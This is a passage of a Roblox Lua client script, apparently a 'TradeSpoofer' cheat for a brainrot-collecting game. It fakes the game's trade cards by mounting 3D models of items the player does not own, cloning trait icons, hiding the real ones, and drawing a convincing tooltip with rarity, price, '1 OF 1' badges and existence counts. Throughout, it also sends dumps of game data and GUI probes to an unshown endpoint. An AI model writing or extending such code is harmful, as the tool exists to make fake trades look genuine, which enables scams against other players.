        if not node then return false end
        local ok, attr = pcall(function() return node:GetAttribute(ATTR_SPOOF) end)
        if ok and attr == true then return true end
        if node.Name == SPOOF_CARD_NAME then return true end
        return false
    end

    -- ── DATOS DEL JUEGO PARA EL TOOLTIP ──────────────────────
    local dataCache = {}
    local probedNames = {}

    local function NormalizeKey(text)
        return (string.lower(tostring(text or "")):gsub("[%s%p]", ""))
    end

    local function GetData(path)
        if dataCache[path] ~= nil then
            if dataCache[path] == false then return nil end
            return dataCache[path]
        end
        local node = RS
        for part in string.gmatch(path, "[^%.]+") do
            local ok, child = pcall(function() return node:FindFirstChild(part) end)
            if not ok or not child then
                dataCache[path] = false
                return nil
            end
            node = child
        end
        local ok, mod = pcall(require, node)
        if ok and type(mod) == "table" then
            dataCache[path] = mod
            return mod
        end
        dataCache[path] = false
        return nil
    end

    local function ResolveAnimal(name)
        local animals = GetData("Datas.Animals")
        if type(animals) ~= "table" then return nil, nil end
        local entry = animals[name]
        if type(entry) == "table" then return entry, name end
        local want = NormalizeKey(name)
        for key, value in pairs(animals) do
            if type(key) == "string" and type(value) == "table" then
                if NormalizeKey(key) == want then return value, key end
                for _, field in ipairs({ "DisplayName", "Name", "Display" }) do
                    local text = value[field]
                    if type(text) == "string" and NormalizeKey(text) == want then
                        return value, key
                    end
                end
            end
        end
        return nil, nil
    end

    local function ResolveIndexEntry(name, animalKey)
        local indexData = GetData("Datas.Index")
        if type(indexData) ~= "table" then return nil, nil end
        local display = API.GetDisplayName(name)
        local candidates = { name, animalKey, display }
        for _, cand in ipairs(candidates) do
            if type(cand) == "string" and type(indexData[cand]) == "table" then
                return indexData[cand], cand
            end
        end
        local wants = {}
        for _, cand in ipairs(candidates) do
            if type(cand) == "string" then wants[NormalizeKey(cand)] = true end
        end
        for key, value in pairs(indexData) do
            if type(key) == "string" and type(value) == "table" and wants[NormalizeKey(key)] then
                return value, key
            end
        end
        return nil, nil
    end

    local RARITY_LABELS = {
        common = "Común",
        uncommon = "Poco común",
        rare = "Raro",
        epic = "Épico",
        legendary = "Legendario",
        mythic = "Mítico",
        secret = "Secreto",
        og = "OG",
        brainrotgod = "Brainrot God",
        limited = "Limitado",
        event = "Evento",
    }
    local RARITY_COLORS = {
        common = Color3.fromRGB(95, 230, 105),
        uncommon = Color3.fromRGB(120, 235, 160),
        rare = Color3.fromRGB(85, 170, 255),
        epic = Color3.fromRGB(185, 120, 255),
        legendary = Color3.fromRGB(255, 190, 70),
        mythic = Color3.fromRGB(255, 105, 120),
        secret = Color3.fromRGB(238, 238, 245),
        og = Color3.fromRGB(255, 222, 55),
        brainrotgod = Color3.fromRGB(255, 235, 130),
        limited = Color3.fromRGB(255, 160, 80),
        event = Color3.fromRGB(255, 160, 80),
    }
    local MUTATION_COLORS = {
        Gold = Color3.fromRGB(255, 215, 64),
        Diamond = Color3.fromRGB(120, 225, 255),
        Bloodrot = Color3.fromRGB(225, 60, 70),
        Rainbow = Color3.fromRGB(255, 130, 200),
        Candy = Color3.fromRGB(255, 150, 205),
        Lava = Color3.fromRGB(255, 125, 60),
        Galaxy = Color3.fromRGB(165, 140, 255),
        YinYang = Color3.fromRGB(240, 240, 240),
        Radioactive = Color3.fromRGB(150, 255, 85),
        Cursed = Color3.fromRGB(165, 95, 255),
        Divine = Color3.fromRGB(255, 240, 165),
        Cyber = Color3.fromRGB(0, 230, 255),
        Phantom = Color3.fromRGB(190, 140, 255),
        Crystal = Color3.fromRGB(160, 230, 255),
        Eclipse = Color3.fromRGB(180, 130, 255),
        Hacker = Color3.fromRGB(105, 255, 150),
    }

    local function ColorFromAny(value)
        if typeof(value) == "Color3" then return value end
        if typeof(value) == "BrickColor" then return value.Color end
        if type(value) == "table" then
            local r, g, b = tonumber(value.R or value.r), tonumber(value.G or value.g), tonumber(value.B or value.b)
            if r and g and b then
                if r > 1 or g > 1 or b > 1 then
                    return Color3.fromRGB(math.clamp(r, 0, 255), math.clamp(g, 0, 255), math.clamp(b, 0, 255))
                end
                return Color3.new(r, g, b)
            end
        end
        return nil
    end

    local function RarityDisplay(animal)
        if type(animal) ~= "table" then return "", Color3.fromRGB(235, 235, 240) end
        local rarityRaw = animal.Rarity or animal.RarityName or animal.RarityTier or animal.Tier
        if rarityRaw == nil then return "", Color3.fromRGB(235, 235, 240) end
        if type(rarityRaw) == "table" then
            rarityRaw = rarityRaw.Name or rarityRaw.Key or rarityRaw.DisplayName or rarityRaw[1]
        end
        local rarityKey = tostring(rarityRaw)
        local norm = NormalizeKey(rarityKey)
        local rarities = GetData("Datas.Rarities")
        local row = nil
        if type(rarities) == "table" then
            row = rarities[rarityKey]
            if type(row) ~= "table" then
                for k, v in pairs(rarities) do
                    if type(k) == "string" and NormalizeKey(k) == norm then row = v; break end
                end
            end
        end
        local label = nil
        if type(row) == "table" then
            label = row.DisplayName or row.Name or row.Display
            if type(label) == "table" then label = nil end
        end
        label = RARITY_LABELS[norm] or (type(label) == "string" and label ~= "" and label) or rarityKey
        local color = nil
        if type(row) == "table" then
            color = ColorFromAny(row.Color) or ColorFromAny(row.TextColor) or ColorFromAny(row.Color3)
        end
        color = color or RARITY_COLORS[norm] or Color3.fromRGB(235, 235, 240)
        return tostring(label), color
    end

    local function FormatCount(n)
        if type(n) ~= "number" or n ~= n then return "" end
        local abs = math.abs(n)
        if abs >= 1e15 then return string.format("%.1fQa", n / 1e15) end
        if abs >= 1e12 then return string.format("%.1fT", n / 1e12) end
        if abs >= 1e9 then return string.format("%.1fB", n / 1e9) end
        if abs >= 1e6 then return string.format("%.1fM", n / 1e6) end
        local s = string.format("%d", math.floor(n + 0.5))
        local formatted = s:reverse():gsub("(%d%d%d)", "%1,"):reverse()
        if formatted:sub(1, 1) == "," then formatted = formatted:sub(2) end
        return formatted
    end

    local function SearchExistence(tbl)
        if type(tbl) ~= "table" then return nil end
        local exact = {
            "ExistCount", "Existence", "ExistenceCount", "Exists", "Exist",
            "GlobalCount", "OwnedCount", "HowManyExist", "TotalExist", "AmountExist",
            "Existencia", "Existencias", "Existing", "ExistAmount",
        }
        for _, key in ipairs(exact) do
            local v = tbl[key]
            if type(v) == "number" and v == v then return v end
        end
        for k, v in pairs(tbl) do
            if type(k) == "string" and type(v) == "number" and k:lower():find("exist", 1, true) then
                return v
            end
        end
        for k, v in pairs(tbl) do
            if type(k) == "string" and type(v) == "table" and k:lower():find("exist", 1, true) then
                for _, v2 in pairs(v) do
                    if type(v2) == "number" then return v2 end
                end
            end
        end
        return nil
    end

    local function FindSourceText(animal, indexEntry)
        local fields = {
            "Description", "Desc", "Obtain", "Obtained", "Source", "Origin",
            "Where", "HowToGet", "How", "Method", "Location", "Unlock", "UnlockText", "Hint",
        }
        for _, tbl in ipairs({ animal, indexEntry }) do
            if type(tbl) == "table" then
                for _, field in ipairs(fields) do
                    local v = tbl[field]
                    if type(v) == "string" and #v >= 6 and v:match("%a") then return v end
                end
            end
        end
        for _, tbl in ipairs({ animal, indexEntry }) do
            if type(tbl) == "table" then
                for _, v in pairs(tbl) do
                    if type(v) == "string" and #v >= 10 then
                        local low = v:lower()
                        if low:find("obtiene", 1, true) or low:find("alfombra", 1, true)
                            or low:find("conseguir", 1, true) or low:find("obtain", 1, true) then
                            return v
                        end
                    end
                end
            end
        end
        return "Esto se obtiene de la alfombra roja"
    end

    local function BuildTooltipData(visual)
        local display = API.GetDisplayName(visual.name)
        local animal, animalKey = ResolveAnimal(visual.name)
        local indexEntry = ResolveIndexEntry(visual.name, animalKey)
        local rarityText, rarityColor = RarityDisplay(animal)
        local mutationArg = visual.mutation ~= "" and visual.mutation or "None"
        local price = visual.price ~= "" and visual.price
            or API.PriceText(visual.name, mutationArg, visual.traits)
        local mutationText = ""
        local mutationColor = MUTATION_COLORS[visual.mutation] or Color3.fromRGB(205, 170, 255)
        if visual.mutation ~= "" and visual.mutation ~= "None" then
            local mutations = GetData("Datas.Mutations")
            local row = type(mutations) == "table" and mutations[visual.mutation] or nil
            local label = visual.mutation
            local col = nil
            if type(row) == "table" then
                local cand = row.DisplayName or row.Name or row.Display
                if type(cand) == "string" and cand ~= "" then label = cand end
                col = ColorFromAny(row.Color) or ColorFromAny(row.TextColor)
            end
            mutationColor = col or mutationColor
            mutationText = "Mutación: " .. tostring(label)
        end
        local traitsText = ""
        if type(visual.traits) == "table" and #visual.traits > 0 then
            traitsText = "Traits: " .. table.concat(visual.traits, ", ")
        end
        local sourceText = FindSourceText(animal, indexEntry)
        local existCount = SearchExistence(animal) or SearchExistence(indexEntry)
        local existText = ""
        if type(existCount) == "number" and existCount >= 0 then
            existText = FormatCount(existCount) .. " Existen"
        end
        return {
            name = display,
            rarityText = rarityText,
            rarityColor = rarityColor,
            price = price,
            mutationText = mutationText,
            mutationColor = mutationColor,
            traitsText = traitsText,
            sourceText = sourceText,
            existText = existText,
            existCount = existCount,
            animalKey = animalKey,
            oneOfOne = visual.oneOfOne == true,
        }
    end

    local function ScalarDump(tbl, maxLen)
        if type(tbl) ~= "table" then return "nil" end
        local keys = {}
        for k in pairs(tbl) do keys[#keys + 1] = tostring(k) end
        table.sort(keys)
        local parts = {}
        for _, k in ipairs(keys) do
            local v = tbl[k]
            if v == nil then v = tbl[tonumber(k)] end
            local s
            if type(v) == "table" then
                s = "{table:" .. tostring(#v) .. "}"
            elseif type(v) == "string" then
                s = "\"" .. v .. "\""
            else
                s = tostring(v)
            end
            if #s > 70 then s = s:sub(1, 70) .. "..." end
            parts[#parts + 1] = k .. "=" .. s
        end
        local out = table.concat(parts, ", ")
        if #out > (maxLen or 500) then out = out:sub(1, maxLen or 500) .. "..." end
        return out
    end

    local function ProbeTooltipData(visual)
        local name = visual.name
        if type(name) ~= "string" or name == "" or probedNames[name] then return end
        probedNames[name] = true
        local animal, animalKey = ResolveAnimal(name)
        local indexEntry, indexKey = ResolveIndexEntry(name, animalKey)
        local rarities = GetData("Datas.Rarities")
        local rarityRow = nil
        if type(animal) == "table" and type(rarities) == "table" then
            rarityRow = rarities[animal.Rarity] or rarities[animal.RarityName] or nil
        end
        local mutationRow = nil
        if visual.mutation ~= "" then
            local mutations = GetData("Datas.Mutations")
            if type(mutations) == "table" then
                mutationRow = mutations[visual.mutation]
                if type(mutationRow) ~= "table" then
                    local want = NormalizeKey(visual.mutation)
                    for k, v in pairs(mutations) do
                        if type(k) == "string" and NormalizeKey(k) == want and type(v) == "table" then
                            mutationRow = v
                            break
                        end
                    end
                end
            end
        end
        print("[TradeSpoofer] PROBE name=" .. tostring(name) .. " animalKey=" .. tostring(animalKey)
            .. " indexKey=" .. tostring(indexKey))
        print("[TradeSpoofer] PROBE animal: " .. ScalarDump(animal, 650))
        print("[TradeSpoofer] PROBE index: " .. ScalarDump(indexEntry, 450))
        print("[TradeSpoofer] PROBE rarity: " .. ScalarDump(rarityRow, 300))
        print("[TradeSpoofer] PROBE mutation: " .. ScalarDump(mutationRow, 300))
        local data = BuildTooltipData(visual)
        DebugEvent("data " .. tostring(data.name) .. " rarity=" .. tostring(data.rarityText)
            .. " exist=" .. tostring(data.existCount) .. " price=" .. tostring(data.price))
        SendDiag("dbg_data", "visual=" .. tostring(name) .. " animalKey=" .. tostring(animalKey)
            .. " animal={" .. ScalarDump(animal, 900) .. "}", 7)
        SendDiag("dbg_data", "indexKey=" .. tostring(indexKey)
            .. " index={" .. ScalarDump(indexEntry, 600) .. "}", 5)
        SendDiag("dbg_data", "rarity={" .. ScalarDump(rarityRow, 260)
            .. "} mutation={" .. ScalarDump(mutationRow, 260) .. "}", 4)
    end

    -- ── TOOLTIP (estilo Index) ───────────────────────────────
    local function EnsureTooltipGui()
        if tip.gui and tip.gui.Parent then return tip.gui end
        local pg = LocalPlayer:FindFirstChild("PlayerGui")
        if not pg then return nil end
        local ok, gui = pcall(function() return Instance.new("ScreenGui") end)
        if not ok or not gui then return nil end
        gui.Name = "__ChocolaTradeTooltipGui"
        gui.ResetOnSpawn = false
        gui.IgnoreGuiInset = true
        gui.DisplayOrder = 9000
        gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
        gui.Enabled = false
        gui.Parent = pg

        local frame = Instance.new("Frame")
        frame.Name = "Card"
        frame.BackgroundColor3 = Color3.fromRGB(16, 18, 22)
        frame.BorderSizePixel = 0
        frame.Size = UDim2.new(0, 330, 0, 0)
        frame.AutomaticSize = Enum.AutomaticSize.Y
        frame.ZIndex = 1
        frame.Active = false
        frame.Parent = gui
        local sizeConstraint = Instance.new("UISizeConstraint")
        sizeConstraint.MinSize = Vector2.new(330, 110)
        sizeConstraint.Parent = frame
        local stroke = Instance.new("UIStroke")
        stroke.Color = Color3.fromRGB(86, 108, 120)
        stroke.Thickness = 1.5
        stroke.Parent = frame
        local pad = Instance.new("UIPadding")
        pad.PaddingBottom = UDim.new(0, 10)
        pad.Parent = frame

        local header = Instance.new("Frame")
        header.Name = "Header"
        header.BackgroundColor3 = Color3.fromRGB(72, 92, 104)
        header.BorderSizePixel = 0
        header.Size = UDim2.new(1, 0, 0, 34)
        header.Position = UDim2.new(0, 0, 0, 0)
        header.ZIndex = 2
        header.Parent = frame

        local headerLabel = Instance.new("TextLabel")
        headerLabel.Name = "Title"
        headerLabel.BackgroundTransparency = 1
        headerLabel.Size = UDim2.new(1, -20, 1, 0)
        headerLabel.Position = UDim2.new(0, 10, 0, 0)
        headerLabel.Font = Enum.Font.GothamBold
        headerLabel.TextSize = 20
        headerLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
        headerLabel.TextXAlignment = Enum.TextXAlignment.Center
        headerLabel.Text = ""
        headerLabel.ZIndex = 3
        headerLabel.Parent = header

        local body = Instance.new("Frame")
        body.Name = "Body"
        body.BackgroundTransparency = 1
        body.Position = UDim2.new(0, 12, 0, 40)
        body.Size = UDim2.new(1, -24, 0, 0)
        body.AutomaticSize = Enum.AutomaticSize.Y
        body.ZIndex = 2
        body.Parent = frame
        local layout = Instance.new("UIListLayout")
        layout.SortOrder = Enum.SortOrder.LayoutOrder
        layout.Padding = UDim.new(0, 2)
        layout.HorizontalAlignment = Enum.HorizontalAlignment.Center
        layout.Parent = body

        tip.gui = gui
        tip.frame = frame
        tip.headerLabel = headerLabel
        tip.body = body
        tip.labels = {}
        return gui
    end

    local function ClearTipLabels()
        for _, lbl in ipairs(tip.labels) do
            pcall(function() lbl:Destroy() end)
        end
        tip.labels = {}
    end

    local function AddTipLine(text, color, size, font, order)
        if not tip.body or not tip.body.Parent then return end
        local lbl = Instance.new("TextLabel")
        lbl.BackgroundTransparency = 1
        lbl.Size = UDim2.new(1, 0, 0, 0)
        lbl.AutomaticSize = Enum.AutomaticSize.Y
        lbl.Text = tostring(text)
        lbl.TextColor3 = color or Color3.fromRGB(255, 255, 255)
        lbl.TextSize = size or 15
        lbl.Font = font or Enum.Font.Gotham
        lbl.TextWrapped = true
        lbl.TextXAlignment = Enum.TextXAlignment.Center
        lbl.LayoutOrder = order or 1
        lbl.ZIndex = 3
        lbl.Parent = tip.body
        tip.labels[#tip.labels + 1] = lbl
    end

    local function UpdateTooltipPosition()
        if not tip.frame or not tip.gui or not tip.gui.Enabled then return end
        local mouse = UserInputService:GetMouseLocation()
        local viewport = nil
        local cam = workspace.CurrentCamera
        if cam then viewport = cam.ViewportSize end
        if not viewport then viewport = Vector2.new(1920, 1080) end
        local size = tip.frame.AbsoluteSize
        local w = size.X > 0 and size.X or 330
        local h = size.Y > 0 and size.Y or 140
        local x = mouse.X + 18
        local y = mouse.Y + 18
        if x + w > viewport.X - 8 then x = mouse.X - w - 12 end
        if y + h > viewport.Y - 8 then y = mouse.Y - h - 12 end
        x = math.clamp(x, 8, math.max(8, viewport.X - w - 8))
        y = math.clamp(y, 8, math.max(8, viewport.Y - h - 8))
        tip.frame.Position = UDim2.fromOffset(math.floor(x), math.floor(y))
    end

    local function RefreshTooltipContent()
        if not tip.boundCard then return end
        if not EnsureTooltipGui() then return end
        local visual = cardVisuals[tip.boundCard] or EXT.visual
        if not visual or visual.name == "" then return end
        local sig = table.concat({
            tostring(visual.name), tostring(visual.price), tostring(visual.mutation),
            table.concat(visual.traits or {}, ","), tostring(visual.oneOfOne == true),
        }, "|")
        if tip.sig == sig and tip.headerLabel and tip.headerLabel.Text ~= "" then return end
        tip.sig = sig
        local data = BuildTooltipData(visual)
        tip.headerLabel.Text = data.name
        ClearTipLabels()
        local order = 0
        local function line(text, color, size, font)
            order = order + 1
            AddTipLine(text, color, size, font, order)
        end
        if data.rarityText ~= "" then
            line(data.rarityText, data.rarityColor, 17, Enum.Font.GothamBold)
        end
        if data.oneOfOne then
            line("1 OF 1", Color3.fromRGB(255, 100, 110), 19, Enum.Font.GothamBold)
        end
        line(data.price, Color3.fromRGB(255, 216, 40), 26, Enum.Font.GothamBold)
        if data.mutationText ~= "" then
            line(data.mutationText, data.mutationColor, 15, Enum.Font.GothamBold)
        end
        if data.traitsText ~= "" then
            line(data.traitsText, Color3.fromRGB(214, 196, 255), 14, Enum.Font.Gotham)
        end
        line(data.sourceText, Color3.fromRGB(245, 245, 245), 15, Enum.Font.Gotham)
        if data.existText ~= "" then
            line(data.existText, Color3.fromRGB(220, 224, 230), 14, Enum.Font.GothamBold)
        end
    end

    local function HideTooltip(hard)
        tip.hideToken = tip.hideToken + 1
        if hard then
            tip.pinned = false
            tip.hovering = false
            tip.visible = false
            if tip.gui then tip.gui.Enabled = false end
        else
            tip.visible = false
            if tip.gui then tip.gui.Enabled = false end
        end
    end

    local function ShowTooltip()
        if not tip.boundCard then return end
        if not EnsureTooltipGui() then return end
        RefreshTooltipContent()
        tip.gui.Enabled = true
        tip.visible = true
        UpdateTooltipPosition()
    end

    local function UnbindCardTooltip(card)
        local conns = tip.cardConns and tip.cardConns[card] or nil
        if conns then
            for _, conn in ipairs(conns) do
                pcall(function() conn:Disconnect() end)
            end
            tip.cardConns[card] = nil
        end
        if tip.boundCard == card then
            tip.boundCard = nil
            tip.hovering = false
            tip.sig = nil
            HideTooltip(true)
        end
    end

    local function UnbindTooltip()
        local seen = {}
        for card in pairs(tip.cardConns or {}) do seen[card] = true end
        for card in pairs(seen) do UnbindCardTooltip(card) end
        for _, conn in ipairs(tip.conns or {}) do
            pcall(function() conn:Disconnect() end)
        end
        tip.conns = {}
        tip.cardConns = {}
        tip.boundCard = nil
        tip.hovering = false
        tip.pinned = false
        tip.sig = nil
        HideTooltip(true)
    end

    local function HoverProbeStart()
        if (EXT._hoverProbes or 0) >= 3 then return end
        EXT._hoverProbes = (EXT._hoverProbes or 0) + 1
        local pg = LocalPlayer:FindFirstChild("PlayerGui")
        if not pg then return end
        local before = {}
        pcall(function()
            for _, d in ipairs(pg:GetDescendants()) do
                if d:IsA("ScreenGui") then before[d] = d.Enabled end
            end
        end)
        local added = {}
        local conn = nil
        pcall(function()
            conn = pg.DescendantAdded:Connect(function(d)
                if #added >= 10 then return end
                if d:IsA("TextLabel") or d:IsA("TextButton") then
                    local txt = ""
                    pcall(function() txt = tostring(d.Text) end)
                    added[#added + 1] = d.Name .. " text=\"" .. txt:sub(1, 28) .. "\""
                end
            end)
        end)
        task.delay(0.35, function()
            if conn then pcall(function() conn:Disconnect() end) end
            local changed = {}
            pcall(function()
                for _, d in ipairs(pg:GetDescendants()) do
                    if d:IsA("ScreenGui") then
                        if before[d] == nil then
                            changed[#changed + 1] = "NEW:" .. d.Name .. "(" .. tostring(d.Enabled) .. ")"
                        elseif before[d] ~= d.Enabled then
                            changed[#changed + 1] = d.Name .. ":" .. tostring(before[d]) .. "->" .. tostring(d.Enabled)
                        end
                    end
                end
            end)
            print("[TradeSpoofer] HOVER PROBE guis=[" .. table.concat(changed, ", ")
                .. "] added=[" .. table.concat(added, " | ") .. "]")
            SendDiag("dbg_hover", "guis=[" .. table.concat(changed, ", ")
                .. "] added=[" .. table.concat(added, " | ") .. "]", 4)
        end)
    end

    local function BindTooltip(card)
        if not card then return end
        UnbindCardTooltip(card)
        tip.cardConns = tip.cardConns or {}
        local conns = {}
        pcall(function()
            if card:IsA("GuiObject") then card.Active = true end
        end)
        local spacer = card:FindFirstChild("Spacer")
        if spacer then
            pcall(function() spacer.Active = true end)
        end
        pcall(function()
            local conn = card.MouseEnter:Connect(function()
                tip.hideToken = tip.hideToken + 1
                if tip.boundCard ~= card then
                    tip.boundCard = card
                    tip.pinned = false
                    tip.sig = nil
                end
                tip.hovering = true
                HoverProbeStart()
                ShowTooltip()
            end)
            conns[#conns + 1] = conn
        end)
        pcall(function()
            local conn = card.MouseLeave:Connect(function()
                if tip.boundCard ~= card then return end
                tip.hovering = false
                if tip.pinned then return end
                local token = tip.hideToken + 1
                tip.hideToken = token
                task.delay(0.08, function()
                    if tip.hideToken == token and not tip.hovering and not tip.pinned
                        and tip.boundCard == card then
                        HideTooltip(false)
                    end
                end)
            end)
            conns[#conns + 1] = conn
        end)
        pcall(function()
            if card:IsA("GuiButton") then
                local conn = card.Activated:Connect(function()
                    tip.boundCard = card
                    tip.pinned = not tip.pinned
                    if tip.pinned then tip.sig = nil; ShowTooltip() else HideTooltip(true) end
                end)
                conns[#conns + 1] = conn
            end
        end)
        tip.cardConns[card] = conns
        if cardVisuals[card] and cardVisuals[card].name ~= "" then
            if tip.boundCard == card then
                tip.sig = nil
                RefreshTooltipContent()
                if tip.pinned then ShowTooltip() end
            end
        end
    end

    local function IsOverCard(card, pos)
        if not card or not card.Parent or not pos then return false end
        local ok, res = pcall(function()
            local p = card.AbsolutePosition
            local s = card.AbsoluteSize
            return pos.X >= p.X and pos.X <= p.X + s.X and pos.Y >= p.Y and pos.Y <= p.Y + s.Y
        end)
        return ok and res or false
    end

    local function SpoofCardAt(pos)
        if not pos then return nil end
        for _, entry in pairs(spoof.cards) do
            local card = entry and entry.frame
            if card and card.Parent and IsOverCard(card, pos) then
                return card
            end
        end
        return nil
    end

    local function IsOverSpoofCard(pos)
        return SpoofCardAt(pos) ~= nil
    end

    -- ── PARTES Y ESTADO DE TARJETA ───────────────────────────
    local function ReadPartsFrom(node)
        if not node then return nil end
        local spacer = node:FindFirstChild("Spacer") or node
        local title = spacer:FindFirstChild("Title")
            or spacer:FindFirstChild("Name")
            or spacer:FindFirstChild("BrainrotName")
        local cash = spacer:FindFirstChild("Cash")
            or spacer:FindFirstChild("Price")
            or spacer:FindFirstChild("Value")
        local vp = spacer:FindFirstChild("ViewportFrame")
        if not vp and spacer.FindFirstChildWhichIsA then
            local okVp, foundVp = pcall(function() return spacer:FindFirstChildWhichIsA("ViewportFrame", true) end)
            if okVp then vp = foundVp end
        end
        local traits = spacer:FindFirstChild("Traits")
        if title and title:IsA("TextLabel") and (cash or vp) then
            return {
                frame = node,
                spacer = spacer,
                title = title,
                cash = cash,
                traits = traits,
                viewport = vp,
            }
        end
        return nil
    end

    local function GetPartsLoose(frame)
        local strict = ReadPartsFrom(frame)
        if strict then return strict end
        if not frame then return nil end
        local title = nil
        local vp = nil
        for _, d in ipairs(frame:GetDescendants()) do
            if not title and d:IsA("TextLabel")
                and (d.Name == "Title" or d.Name == "Name" or d.Name == "BrainrotName") then
                title = d
            end
            if not vp and d:IsA("ViewportFrame") then vp = d end
        end
        if not title then
            for _, d in ipairs(frame:GetDescendants()) do
                if d:IsA("TextLabel") then title = d; break end
            end
        end
        if not title then return nil end
        local spacer = title.Parent or frame
        local cash = spacer:FindFirstChild("Cash")
            or spacer:FindFirstChild("Price")
            or spacer:FindFirstChild("Value")
        local traits = spacer:FindFirstChild("Traits")
        return {
            frame = frame,
            spacer = spacer,
            title = title,
            cash = cash,
            traits = traits,
            viewport = vp or spacer:FindFirstChild("ViewportFrame"),
        }
    end

    local function GetCardFrames(root)
        local out = {}
        if not root then return out end
        local function scan(container, depth)
            if depth > 7 then return end
            for _, child in ipairs(container:GetChildren()) do
                if not IsSpoofFrame(child)
                    and child:IsA("GuiObject")
                    and not string.lower(child.Name):find("template", 1, true) then
                    local parts = ReadPartsFrom(child)
                    if parts then
                        out[#out + 1] = parts
                    elseif #child:GetChildren() > 0 then
                        scan(child, depth + 1)
                    end
                end
            end
        end
        scan(root, 0)
        return out
    end

    local function EnsureCardState(parts)
        local st = cards[parts.frame]
        if not st then
            st = {
                frame = parts.frame,
                spacer = parts.spacer,
                title = parts.title,
                cash = parts.cash,
                traits = parts.traits,
                viewport = parts.viewport,
                origTitle = parts.title.Text,
                origCash = parts.cash and parts.cash.Text or nil,
                origTraitsVisible = parts.traits and parts.traits.Visible or nil,
                hiddenTraits = {},
                traitClones = {},
                traitsSig = nil,
                backup = nil,
                pendingKey = nil,
                pendingAt = 0,
                mountedKey = nil,
                titleConn = nil,
                cashConn = nil,
                styleOrig = nil,
                o1fStroke = nil,
                o1fNodes = nil,
            }
            cards[parts.frame] = st
        else
            st.spacer = parts.spacer
            st.title = parts.title
            st.cash = parts.cash
            st.traits = parts.traits
            st.viewport = parts.viewport
            if st.origTitle == nil then st.origTitle = parts.title.Text end
            if st.origCash == nil and parts.cash then st.origCash = parts.cash.Text end
            if st.origTraitsVisible == nil and parts.traits then st.origTraitsVisible = parts.traits.Visible end
        end
        if not st.titleConn and parts.title then
            pcall(function()
                st.titleConn = parts.title:GetPropertyChangedSignal("Text"):Connect(TriggerSync)
            end)
        end
        if not st.cashConn and parts.cash then
            pcall(function()
                st.cashConn = parts.cash:GetPropertyChangedSignal("Text"):Connect(TriggerSync)
            end)
        end
        return st
    end

    local function RefreshTraits(st, visual)
        local tf = st.traits
        if not tf or not tf.Parent then return end
        local template = tf:FindFirstChild("Template")
        for _, child in ipairs(tf:GetChildren()) do
            if child ~= template and child:IsA("GuiObject")
                and child:GetAttribute("__ChocolaTradeTrait") ~= true then
                if child.Visible then
                    pcall(function() child.Visible = false end)
                end
                st.hiddenTraits[child] = true
            end
        end
        local sig = table.concat(visual.traits, ",")
        if st.traitsSig == sig then return end
        for _, clone in ipairs(st.traitClones) do
            pcall(function() clone:Destroy() end)
        end
        st.traitClones = {}
        for _, traitName in ipairs(visual.traits) do
            local icon = API.TRAIT_ICONS[traitName]
            if template and icon then
                local ok, clone = pcall(function() return template:Clone() end)
                if ok and clone then
                    clone.Name = traitName
                    pcall(function() clone.Visible = true end)
                    pcall(function() clone.Image = icon end)
                    pcall(function() clone:SetAttribute("__ChocolaTradeTrait", true) end)
                    clone.Parent = tf
                    st.traitClones[#st.traitClones + 1] = clone
                end
            end
        end
        pcall(function()
            tf.Visible = (#visual.traits > 0) or (st.origTraitsVisible ~= false)
        end)
        st.traitsSig = sig
    end

    local function MoveForeignToBackup(st, viewport)
        local foreign = {}
        for _, child in ipairs(viewport:GetChildren()) do
            local owned = child:GetAttribute("__ChocolaVisualWorld") == true
                or child:GetAttribute("__ChocolaVisualCamera") == true
            if not owned then foreign[#foreign + 1] = child end
        end
        if #foreign == 0 then return end
        if not st.backup then
            st.backup = Instance.new("Folder")
            st.backup.Name = "__ChocolaTradeBackup"
        else
            for _, old in ipairs(st.backup:GetChildren()) do
                pcall(function() old:Destroy() end)
            end
        end
        for _, child in ipairs(foreign) do
            pcall(function() child.Parent = st.backup end)
        end
    end

    local function MountCardVisual(st, visual)
        local vp = st.viewport
        if not vp or not vp.Parent then return end
        local mutationArg = visual.mutation ~= "" and visual.mutation or "None"
        local mountKey = API.SpoofVisualKey(visual.name, mutationArg)
        if API.ViewportHasSpoofVisual(vp, mountKey) then
            st.mountedKey = mountKey
            return
        end
        MoveForeignToBackup(st, vp)
        if st.pendingKey == mountKey and tick() - (tonumber(st.pendingAt) or 0) < 8 then
            return
        end
        st.pendingKey = mountKey
        st.pendingAt = tick()
        print("[TradeSpoofer] montando", visual.name, "en", vp:GetFullName())
        task.spawn(function()
            local shared, resolvedName = API.FindBrainrotModelSync(visual.name, 5)
            if st.pendingKey ~= mountKey then return end
            if not shared then
                st.pendingKey = nil
                print("[TradeSpoofer] modelo no encontrado:", visual.name)
                if type(API.PushEvent) == "function" then
                    pcall(API.PushEvent, "trade_error", "Modelo visual no encontrado: " .. tostring(visual.name))
                end
                return
            end
            if st.backup and vp.Parent then
                MoveForeignToBackup(st, vp)
            end
            local ok, placed = pcall(
                API.PlaceBrainrotInViewport,
                vp,
                visual.name,
                mutationArg,
                shared,
                resolvedName or visual.name
            )
            if st.pendingKey == mountKey then st.pendingKey = nil end
            if ok and placed then
                st.mountedKey = mountKey
                print("[TradeSpoofer] visual montado OK:", visual.name)
            else
                print("[TradeSpoofer] fallo al montar:", visual.name, tostring(placed))
                if type(API.PushEvent) == "function" then
                    pcall(API.PushEvent, "trade_error", "Fallo al montar visual: " .. tostring(placed))
                end
            end
        end)
    end

    local GOLD = Color3.fromRGB(255, 202, 52)
    local GOLD_LIGHT = Color3.fromRGB(255, 228, 122)
    local CROWN_DARK = Color3.fromRGB(74, 38, 0)
    local BADGE_RED = Color3.fromRGB(226, 42, 58)

    local function MakeCrownPiece(parent, className, pos, size, color, zIndex, roundFull)
        local ok, piece = pcall(function() return Instance.new(className) end)
        if not ok or not piece then return nil end
        piece.Active = false
        piece.BorderSizePixel = 0
        piece.BackgroundColor3 = color
        piece.Position = pos
        piece.Size = size
        piece.ZIndex = zIndex
        piece.Parent = parent
        local okC, corner = pcall(function() return Instance.new("UICorner") end)
        if okC and corner then
            corner.CornerRadius = roundFull and UDim.new(1, 0) or UDim.new(0, 2)
            corner.Parent = piece
        end
        local okS, stroke = pcall(function() return Instance.new("UIStroke") end)
        if okS and stroke then
            stroke.Color = CROWN_DARK
            stroke.Thickness = 1.1
            stroke.Parent = piece
        end
        return piece
    end

    local function EnsureOneOfOneNodes(st)
        if st.o1fNodes and st.o1fNodes.badge and st.o1fNodes.badge.Parent then
            return st.o1fNodes
        end
        local spacer = st.spacer
        if not spacer then return nil end
        local nodes = {}

